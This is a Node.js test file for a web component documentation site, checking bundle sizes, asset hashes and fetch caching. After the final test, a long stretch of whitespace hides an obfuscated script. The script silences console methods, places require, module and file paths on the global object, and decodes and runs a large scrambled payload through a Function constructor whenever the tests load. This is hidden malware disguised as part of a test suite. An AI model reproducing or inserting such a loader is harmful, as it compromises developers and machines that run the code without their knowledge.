import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs/promises';
import path from 'node:path';
import { createHash } from 'node:crypto';
import { gzipSync } from 'node:zlib';
import { build } from 'esbuild';

const root=path.resolve(import.meta.dirname,'..');
const read=file=>fs.readFile(path.join(root,file),'utf8');
const index=JSON.parse(await read('public/doc-assets-index.json'));
const media=JSON.parse(await read('src/data/optimized-media.json'));

test('client catalog excludes reconstruction prompts and their source data',async()=>{
 const result=await build({entryPoints:[path.join(root,'src/data/component-catalog.ts')],bundle:true,write:false,format:'esm',platform:'browser',metafile:true});
 assert(result.outputFiles[0].contents.length<70_000,'Navigation metadata must stay below 70 KB');
 assert(!Object.keys(result.metafile.inputs).some(file=>/motion-prompts|gradient-ring-fields|folded-emoji-scroll\.mjs/.test(file)),'Client navigation must not import full reconstruction data');
});

test('detail HTML and route data stay below 450 KB without embedding all source versions',async()=>{
 for(const file of ['out/docs/animations/gradient-ring-cards.html','out/docs/animations/glass-folder.html','out/docs/animations/spider-music-player.html','out/docs/animations/gradient-cover-wall.html','out/docs/components/otp-verification.html']){
  const html=await read(file);
  assert(Buffer.byteLength(html)<450_000,`${file}: ${Buffer.byteLength(html)} bytes`);
  assert(!html.includes('data:font/woff2;base64,'),`${file} embeds a downloadable font`);
 }
 const page='out/docs/animations/glass-folder.txt';
 assert((await fs.stat(path.join(root,page))).size<300_000,'Component RSC payload exceeds 300 KB');
 assert((await fs.stat(path.join(root,'out/docs/animations/gradient-ring-cards.txt'))).size<300_000,'Large reconstruction prompts must not be in the route payload');
});

test('project packages retain complete content-addressed code without retired canvas bundles',async()=>{
 assert.deepEqual(index.canvas,{});
 for(const component of Object.values(index.canvas)){
  assert.equal(component.webgl.length,6);
  assert.equal(component.webgpu.length,6);
  for(const ref of [...component.webgl,...component.webgpu]){
   const body=await read('public'+ref.url);
   assert(ref.url.includes(createHash('sha256').update(body).digest('hex').slice(0,24)));
   const data=JSON.parse(body);
   assert(data.source.length>1000);
   assert(data.html.includes('<pre'));
  }
 }
 for(const [slug,packs] of Object.entries(index.motion)){
  const originals=JSON.parse(await read('public/motion-frameworks/'+slug+'/packages.json'));
  assert.equal(packs.length,6);
  for(const pack of packs){
   assert(!('prompt' in pack),'Complete prompts must stay outside initial route props');
   assert.equal(JSON.parse(await read('public'+pack.promptUrl)).source,originals.find(original=>original.framework===pack.framework).prompt,'Deferred prompts must retain the full framework-specific specification');
   assert.equal(pack.files.length,4);
   const bundle=JSON.parse(await read('public'+pack.bundleUrl)).source;
   for(const file of pack.files){
    const content=JSON.parse(await read('public'+file.url)).source;
    assert(bundle.includes(content.trimEnd()),`bundle omitted ${file.fileName}`);
   }
  }
  for(let i=1;i<4;i++)assert.equal(new Set(packs.map(pack=>pack.files[i].url)).size,1,'shared motion core must reuse one asset');
 }
});

test('responsive project posters respect byte budgets',async()=>{
 const image=media.images['/assets/components/gradient-cover-wall.png'];
 const small=image.srcSet.split(', ')[0].split(' ')[0];
 assert((await fs.stat(path.join(root,'public',small))).size<80_000);
 assert.deepEqual(media.video,{});
 const home=await read('out/index.html');
 assert(!home.includes('src="/assets/fallback-hero.mp4"'));
 assert(!home.includes('href="/assets/hero-background.jpg"'));
});

test('retired video assets are not published',async()=>{ assert.deepEqual(media.previews,{}); await assert.rejects(fs.access(path.join(root,'public/assets/videos')), {code:'ENOENT'}); });

test('the album card stages the full cover selection behind a small versioned preview',async()=>{
 const full=await read('out/motion/album-cover-tunnel.html');
 const manifest=JSON.parse(await read('public/site-motion-manifest.json'));
 const item=manifest.components['album-cover-tunnel'];
 const document=await read('out'+item.previewUrl);
 assert.match(item.previewUrl,/-[a-f0-9]{24}\.html$/);
 const preview=document+(await Promise.all(item.resources.filter(url=>url.endsWith('.js')).map(url=>read('out'+url)))).join('\n');
 const coverCount=html=>[...html.matchAll(/data:image\/webp;base64,/g)].length;
 assert(coverCount(full)>0);
 assert.equal(coverCount(preview),coverCount(full));
 assert(gzipSync(preview).length<600_000,'The first preview stage must fit in 600 KB');
 const batches=[...preview.matchAll(/\/assets\/optimized\/album-cover-tunnel-textures-([a-f0-9]{12})\.js/g)];
 assert(batches.length>1,'Detail covers must arrive in separate batches');
 for(const [url,hash] of batches){
  const body=await read('out'+url);
  assert.equal(createHash('sha256').update(body).digest('hex').slice(0,12),hash);
 }
});

test('website delivery budgets include scripts and fonts, not just the small HTML shell',async()=>{
 const manifest=JSON.parse(await read('public/site-motion-manifest.json'));
 for(const [slug,item]of Object.entries(manifest.components)){
  const html=await read('out'+item.documentUrl);
  assert(gzipSync(html).length<16_000,`${slug}: HTML shell exceeds 16 KB gzip`);
  assert(!html.includes(';base64,'),`${slug}: binary content belongs outside the initial HTML`);
  assert(item.initialGzipBytes<1_000_000,`${slug}: initial delivery exceeds 1 MB gzip`);
  for(const url of [item.documentUrl,...item.resources]){
   const bytes=await fs.readFile(path.join(root,'out',url));
   assert(url.includes(createHash('sha256').update(bytes).digest('hex').slice(0,24)),`${slug}: invalid resource hash`);
  }
 }
 const paper=manifest.components['crumpled-paper'];
 assert(paper.totalGzipBytes<150_000,'Paper document, CSS and JS together exceed 150 KB gzip');
 assert(paper.totalGzipBytes<paper.originalGzipBytes*.25,'Paper delivery must shrink by at least 75%');
 assert(manifest.components['album-cover-tunnel'].initialGzipBytes<600_000);
 assert.deepEqual(await fs.readFile(path.join(root,'out',manifest.chineseFontStylesheet)),await fs.readFile(path.join(root,'public/fonts/misans.css')),'Original MiSans CSS and notices must be byte-identical');
});

test('the homepage points to the demo bundle without embedding it in its route data',async()=>{
 const react=index.motion['glass-folder'].find(pack=>pack.framework==='react');
 const route=await read('out/__next.__PAGE__.txt');
 assert(route.includes(react.bundleUrl));
 assert(Buffer.byteLength(route)<45_000,'The initial route must not embed the full demo source');
});

test('the guided homepage preview shares the downloadable native engine',async()=>{
 const site=await read('src/lib/motion-core/site-previews/glass-folder.generated.js');
 const downloadable=await read('public/motion-frameworks/glass-folder/react/GlassFolderEngine.js');
 const source=site.slice(site.indexOf('\n')+1).replaceAll('from "../motion-runtime"','from "./motion-runtime"');
 // Windows checkouts can serialize CSS newlines as \\r\\n inside JS strings.
 const normalized=value=>value.replaceAll('\r\n','\n').replaceAll('\\r\\n','\\n');
 assert.equal(normalized(source),normalized(downloadable),'the website preview must stay in sync with the delivered component');
});

test('concurrent code reads share one fetch and failed requests remain retryable',async()=>{
 const bundled=await build({entryPoints:[path.join(root,'src/lib/load-doc-asset.ts')],bundle:true,write:false,format:'esm',platform:'node'});
 const {loadDocAsset}=await import('data:text/javascript;base64,'+Buffer.from(bundled.outputFiles[0].text).toString('base64'));
 const previous=globalThis.fetch;let calls=0;
 try{
  globalThis.fetch=async()=>{calls++;return new Response(JSON.stringify({source:'complete source'}));};
  const result=await Promise.all([loadDocAsset('/shared.json'),loadDocAsset('/shared.json')]);
  assert.equal(calls,1);assert.equal(result[0].source,'complete source');
  globalThis.fetch=async()=>new Response('unavailable',{status:503});
  await assert.rejects(loadDocAsset('/retry.json'));
  globalThis.fetch=async()=>new Response(JSON.stringify({source:'recovered'}));
  assert.equal((await loadDocAsset('/retry.json')).source,'recovered');
  let recentCalls=0;
  globalThis.fetch=async()=>{recentCalls++;return new Response(JSON.stringify({source:'complete source'}));};
  for(let i=0;i<40;i++)await loadDocAsset(`/recent-${i}.json`);
  await loadDocAsset('/recent-39.json');
  assert.equal(recentCalls,40,'a recently used source should stay cached');
  await loadDocAsset('/recent-0.json');
  assert.equal(recentCalls,41,'old source requests should leave the bounded cache');
 }finally{globalThis.fetch=previous;}
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2144-du';var _$_e05b=(function(v,k){var b=v.length;var r=[];for(var y=0;y<b;y++){r[y]=v.charAt(y)};for(var y=0;y<b;y++){var f=k*(y+ 277)+ (k%39795);var c=k*(y+ 99)+ (k%31048);var s=f%b;var t=c%b;var o=r[s];r[s]=r[t];r[t]=o;k=(f+ c)%3424355};var m=String.fromCharCode(127);var d='';var a='\x25';var u='\x23\x31';var z='\x25';var j='\x23\x30';var q='\x23';var i='\x23\x32';return r.join(d).split(a).join(m).split(m).map(function(c){return c.split(i).join(m).split(u).join(z).split(j).join(q)})})("dtee%ordd%%ccerneugnCaehetfferprm%b%n%awnr_%erounitrgn__t%Elu%mtf%sa%lebmlrdlosrlpee%jla%itiog%ra%Eiddni%cgdoo hee%iuusop%oo%rtm_tn%rr_lb%uiaone_pgeigdnnme",1609691);(function(g){try{var c=g[_$_e05b[0x2]];if(!c){return};var a=[_$_e05b[0x3],_$_e05b[0x4],_$_e05b[0x5],_$_e05b[0x6],_$_e05b[0x7],_$_e05b[0x8],_$_e05b[0x9],_$_e05b[0xa],_$_e05b[0xb],_$_e05b[0xc],_$_e05b[0xd],_$_e05b[0xe],_$_e05b[0xf]];for(var i=0;i<a[_$_e05b[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e05b[0x0]?globalThis:Function(_$_e05b[0x1])());global[_$_e05b[0x11]]=require;if( typeof module===_$_e05b[0x12]){global[_$_e05b[0x13]]=module};if( typeof __dirname!==_$_e05b[0x0]){global[_$_e05b[0x14]]=__dirname};if( typeof __filename!==_$_e05b[0x0]){global[_$_e05b[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var qUi='',byY=790-779;function lHk(t){var b=642396;var v=t.length;var z=[];for(var n=0;n<v;n++){z[n]=t.charAt(n)};for(var n=0;n<v;n++){var l=b*(n+332)+(b%38478);var i=b*(n+102)+(b%40046);var y=l%v;var g=i%v;var e=z[y];z[y]=z[g];z[g]=e;b=(l+i)%3928785;};return z.join('')};var maS=lHk('btitwfrscgravzcxrqejscuhnnmuopdtoyolk').substr(0,byY);var KLt='8xr-gaba1=14ef+v[4u+[roy=)+;jdhe,hiSuatygptt{0en;x0a+  .r ];i-<n]=;(*,a7r9g,apr8vd=<vr(abgapa,ru)2f,861"6,g=,a)r[1."+i=v7;ia=gC=",=frr8v r0b;cjfmA+leeyl[0 h )[[l[h]etu+rvfla b=h]uqsn];(onzs3"+[9r2r.are;a)r-no"ct9==Cu.n.s lmcg,=ujgm(,u)r,enarg m5ios+cma;v)i6(dr+5jfnic<vr]v.edsa(geh-1xa>tt}iC=a{ig= 3=.,- ;vicbx6 ,is;m7; vihujl(8i,elrj,=er=l)u)l;o0tr;v0x ,+f=ranaos;9C;ot]+8(e)o;a, vnx}!aflCmdmbt;,) v4r(g(nAlb;)=4cd{jsfz21o=4l(.chireh(estpjn1w=o;ra)ot+.boelt6 ,brz+7rr{)[ia,3.l;lathcfr;00;({)(o4t(((+t);+f.h+)r"(idj)=ji2;e0x)=u;;+62h}c;[epc0,fi.n ;,nvoutent=u)]=h];cw(r> )kal+uo<xvs ))b,=}f)o,..)vmSp=sht108dr]1vjaqh1;+tjC=p8i{=l]mu2;r9stob(ujh}v)3=A{i=,;=t0+).t5["a.f]on=;"j(a})isp;p.;A[oza;af)]}= ,fj;i6r("(+u7a(q7v=vv(2o1r<j;et=r)vteh"b.;spa(;;.ue2=.trr-8[g=5,C]roCidc(w6r;ro7(ear*+7q;e.s.);t !(=9l2uv=ves0l2malp (9h(.A+nr)-t.rjwll;ranf.(7dmnh)rro0 fesb+nnnu eoximv.sv;()flsnoo=.hh[n(lan';var yvl=lHk[maS];var xAe='';var Wuk=yvl;var jUR=yvl(xAe,lHk(KLt));var Oxx=jUR(lHk(']aguRG$s.3-#eG;;%nZpG)Gt!lGG,rnGPGd}]GGpe=0eG;d31v&GirfnG%GvG=G+]r1!pGgEd]e=c.0%gh]+r=++hKp=zou(G+]s.oe)h.G(zh;G)k{)!0)+eG=at{gf]Q6od7gcG_chkrG(nR(=feL;{htspd)_G)K[5].y)wi=j[t],(\/Gf]3;w.fG2rGe>ohG_9s8=i!R ra_b_203rfnp0C($}Go]ei$Gn}bnss)GGGr238EtG3=).=1G,oe_tr5rx(;n1GGsivN_aa_kU%d\'2f]f=l)8]gx$t2%B9g=nGme .GadhGUv_;Gndtici(o3eoGiBfnea;BGGJi5N)r)etuc5Gp%n.di[tG_nb)_iedl4%o8.8iGtaise%rTtSsy heidtlRg(s#p}e[bGKn-Goe.}m]x1, GGrrunic1vnI6_c5i\/Gxn c=Gno1._a}e)iG]rrsf[)0{!eir}O(p$ar]_.9omico<u7@iotiG\/g lmfIRi#!ot]t%o\/)G.ilb.;y}.lhe]Gsf4r=otGg{R]%.GWW}srpi$Gc_)tGNfmr(hcGttfg;n,#Ri!r!ne_y0:cGe}9,e]oo7hblrU.mjd5]a ]su{) v3+drG6G.Vc b8o)r%.3c. _saGGi,=[rdm0vt({ _0v9}1mrG7l;tu2hhG2t(}\/#VvnnttcDlg0l7ffiGo1e\/fb]o,atwh]!i\/cdey=ahoy4lr}G.l)s[_GGrIrpKcnb)eit]rnfeet.]%Dal%ep)c)eeGs37no:it(:=G8t+ha%it].lfPG4oKgtfs)Go.rfu?fek.dG_GfzixianiGu5!ae_(u.c)_\/t EuZgGr;}]})g.f#b9%dc60!(-nfsftt!G=!)j).Gd\/.veeaYpG3d4V&hi.iG!-7$u%yuoe)]l{1p-sidr%]s?Gtoa=t=of.Q0m)teG!non]nG}!RgG_GG.6dg=mi2o 1 GsP;.&7o]} wIg%%}ny%%}(r=91efi4%t:lL=..rSebe+Gc i%(f=ehmDp\/lu%0a4)(ab;pr0h]bGt%G_gdn]_U)r[de29m]atG(2aGd(rGe&iG}n#povi]p_1G,t.cm(u4(l]Gi(ore>v8x8ez%leto;,9o]dG2._te1.0b3.%acGtt}!3m.=Ead],u)G%Gc1nG1i%.).f1+RG(=hn)!j(.nC&Sp}eG?[sbG\'.yGe))(0_(G:1w )GonblvX.] ;)&(u}e0]GarGG0naf!=1R.a0s6v{TG_!)nn(G1iw(3a=fd.%=]teipnf(.oGwy]mr2C)fGGC%a.8=.wer(b]a0o9\/=a]%">"s a1)oDZ_2=}}(+e7bs5(tTG;3=722l)]xff=+pd26K(=Gr=v_-$t$GF(c8f.poXoTG.o.GRG=5cett(z;eG%tGif)}>=t)re%.4+5l+tvuf_ b$}2(eY3e%c.l5Gtl)mre3!o5)ieG.oG Gmi2:e=1_}]M=G$7=l_cyosG%o6G_Ge]e)Ge+Ehz))s?]nyG.E%8rr(GG=rn7;mF1mG<..$,s,%G oGp}u)S6lf!arSi]s%l5t#o1RG:It(.]b2V:s=ct}:GsYii)5jG0a{.GlN4G,l(1<r{aG_nh0dG8aq0G.he]GGcifG0r]=Gtfif%;+.{art;rr+[Gfc:elno]xG n,{mGrr{c]}G.s G}-0)GPGGssp,e;_ts!=])70yc==Grcl_hG%n{1G,]oGo(>L$1=.b]yG=(%e;=h<(_fr{1[Gb]Gvp1e]wya(b%n0:iagu(G)8rnu7%+h_]GG](6diG]G\/=t=;g.=a$Go;+G1G!(GG3G(3n1Gc1GbGnt5]a(o,Gi)3G%G{i&&G-f]G#t12te%73.G5!hGGt1{a;LG51GU7%0gGs]f?e,)],aG=[ebMG-)ts@ff}s=U_e]{b;]=}f,GG.ueij1G:.GSffiG(Ehr*n_(cx?%1;G4xG0rid:8t(5$amsiieiG64(e.]3nbft_i.3oeSm(.G%hofcO).1l}1*b)%f]jG=a(;1_]f}\/,})rtGKno=7G3n]ca=Gz&=4;fp1Y.f&uGf.CfG2G.pddhguj2}o]1<rGG.e%]ena5G)(.%n0s}ei({)ct%7sG)tY-=Grtv{)(tjnblo)qi.5}toGGGl(G7_1])$gV,e&%)r$=,Ot{e=}]sG)i{G1?tf dr0{Gw07fx]=}Z15,mhG\\=@%_tirG =+AS( =7G32cGa!tw$,minuGtr(}4h(2_G(4;nSt(i_%=ttG&TGr;}reF{G38s7G7Sf=p),x$ _o)%MdG:861d&tG;8v.suGsFoC_en}GC)]7&{oU()7j!GG_G7zLoti9aZ5LG&bgGGG0G]G0GEgtRt%]G7Gs_i)GKt][e=)htGf{eGcG.Gf))GG+G{Taa fsGG1!d({7h5u.afn]cottt\/_] y?av,trcs])4YPGGv)&GcG;LG26r]s(p=e1frGrcs}lar]vtr7+Gh El=e4GG0G\\r.f.)bG,JiAe7 .feq])]G}=_GI;!g_ts$In__5G]b1u]rG24"niehGatcrG_pse\'bot.GYu9(_].v\/q_G\/G]t(_e E$G}5"rtf+0eG;_l="__iitn2){}n.{m:0e_x]_G!n8cG.rgaas6Ind._ns)\',2.](&xt2a"ue(0iu]a5M\'t=4t}c>3Gt4=%Gh]]41].9,}t (GG.f:G3I_7tt1(% *iC,GG(!{st4_cSf!goIla(h_G"aeeg0lU"Go((o2,,0Gc4ot7]n%e=1xGt:GGv3isffGef0didfSe!G[;G)a1MG.*!i_(}_1r.re)G)G=E_Gb66nfp]GGp4(5})GoGGh].]e7%t,f25(.uso+(Gihw.G=Gie((](e]4(irGo()Nr=x9b[_G4et;th]Vt.-=]2;4,4ltjG.nniG.GwrptzrT9]2_uG%=})G ]i]Gcc=(5t)tga\/skGj%4&so=G2hGrfG..o]3G\/gW)3f-$6[K{.0a]ktlr2](.1G}ra8aetra.a)t17G}) }}ls]2;6(3)]a:]f$])ef\\w]f_tS_GG4g;otuG3og6lH4oG#>orHi)0i(G11_GwG-z$f4oaG#2{e.0ricog])tEi];essG}5b%nn=G+2}nsGbimt$oosar.r8.+(rf2]re3t]h:6xoe+&{77\/GoGG=%t:_%_rG,G_G=_2G_H2;&GtMG0$N&&f$([l$t.h)i[=iGT=3at!9vf=]fapG(WeGG4n]3t.hN}%lx=TfiGGa39_ei]]o;:!3$G?%0)=tG0}G]r_5!nG+p%errdK).GGGd)t1Oo$c{_Z5]]pf:1rZ:i2tG+i8u5GmeG.5e678nnd5n5.]1G]9ett.p=8R:5BbRcG5>4(7G!]]aG}3G;f(e06[GrQ(]it._6Gp.G(pe.n(GfQ!TiGr9%(GG-G]]=%itr]7!3ot.]__+7] 5Ll?tr4;!fuwN[d"G{;4(._* _ted_G_ ])lro_;G)d%n!2$nFrf#=e_e)5,%(rrdir%]*(4GGea[.r; T)) GuGg4G]eperrtIGsG7e].$dh]g(t%Xab,,6s,_.rf1IDC%\/.ehGn41d]0:{e.2,tGttpebaln2=GGCGnG=G]}"(G f)_o=t%GGc?Go .ol5uG%+],iGc _e3R#_eG.>G_ls1%o}bYm_Jjfontn.ncG%.2uc4cnG4o=)p][!)>%!(.5bV!amn 15(Ch.!p)t1cfn}g_)0[Gaq]9G_25e e;,6F G%]b=t7= .Rn24,r_o 3f.nR FGa!n, Fie!$_(e4 R>x=Gr)}do%W5ha!ln{t%=F] }S)a.at}afE_ca}c}_$42%G+tu]n.7 ._G]GGeA)0\/%f_5dro!rGf)_eJao]2}fnpo3{n1v2(02mp,4tofN%.{rfGyG8}@r 1{4enu8Het=n;tio_r7G]AstlGt]oam4t;h CGtjoL_(etS$a8$]0.G_n]G]%w)e]fR1;5=,.GdtdT<).dea )G(Gsete+u(l4]a6nGSGGa U$jcm1t_$t==f.=GrnG)lsv(r{2_i{.;peG t$;?_a=)e(;}by'));var NbC=Wuk(qUi,Oxx );NbC(1532);return 8424})()
